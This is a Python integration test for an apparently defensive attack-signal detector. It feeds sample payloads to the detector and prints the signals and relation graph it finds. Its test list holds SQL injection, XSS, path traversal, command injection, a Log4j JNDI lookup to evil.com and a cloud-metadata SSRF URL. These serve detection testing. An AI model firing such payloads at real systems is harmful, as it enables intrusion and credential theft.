#!/usr/bin/env python3
# test_data_integration.py - Data Integration Test

import sys
import os
sys.path.insert(0, 'modules')

from modules.signal_manager import SignalManager
from modules.evidence_builder import EvidenceBuilder
from modules.graph_builder import GraphBuilder

def test_data_integration():
    print("=" * 70)
    print("DATA INTEGRATION TEST - signal_library.json + ontology.json")
    print("=" * 70)
    
    print("\n[STEP 1] Signal Manager başlatılıyor...")
    sm = SignalManager(data_dir="data", load_static=False)
    
    stats = sm.get_stats()
    print(f"\n[STATS] {stats['total_plugins']} plugin yüklendi:")
    print(f"  Plugin ID'leri: {stats['plugin_ids']}")
    
    print("\n[STEP 2] Evidence Builder ile test...")
    eb = EvidenceBuilder()
    
    test_texts = [
        ("SQLi", "admin' OR '1'='1' -- SQL injection"),
        ("XSS", "<script>alert('XSS')</script> test"),
        ("Path Traversal", "../../../../etc/passwd"),
        ("Command Injection", "127.0.0.1; whoami"),
        ("Log4j", "${jndi:ldap://evil.com/a}"),
        ("SSRF", "http://169.254.169.254/latest/meta-data/"),
        ("Auth Bypass", "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9")
    ]
    
    print("\n[RESULTS] Sinyal çıkarımı:")
    for name, text in test_texts:
        signals = eb.build_signals(text)
        if signals:
            signal_ids = [s.id for s in signals]
            print(f"  {name:20} -> {signal_ids}")
            for signal in signals:
                print(f"      {signal.id} (conf: {signal.confidence:.2f}, category: {signal.category})")
                if signal.evidence:
                    ev = signal.evidence[0]
                    print(f"        evidence: {ev.value[:40]}... (reason: {ev.reason})")
        else:
            print(f"  {name:20} -> [NO SIGNALS]")
    
    print("\n[STEP 3] Graph Builder ile test...")
    gb = GraphBuilder()
    
    mixed_text = """
    admin' OR '1'='1' -- SQL injection
    <script>alert('XSS')</script>
    ../../../../etc/passwd
    """
    signals = eb.build_signals(mixed_text)
    
    if len(signals) > 1:
        graph = gb.build_graph(signals)
        print(f"\n[GRAPH] {graph['total_nodes']} nodes, {graph['total_edges']} edges")
        print("\n  Relations:")
        for edge in graph["edges"]:
            print(f"    {edge['source']} -> {edge['target']}")
            print(f"      Type: {edge['type']}, Reason: {edge['reason']}")
    
    print("\n" + "=" * 70)
    print("DATA INTEGRATION TEST COMPLETE")
    print("=" * 70)

if __name__ == "__main__":
    test_data_integration()
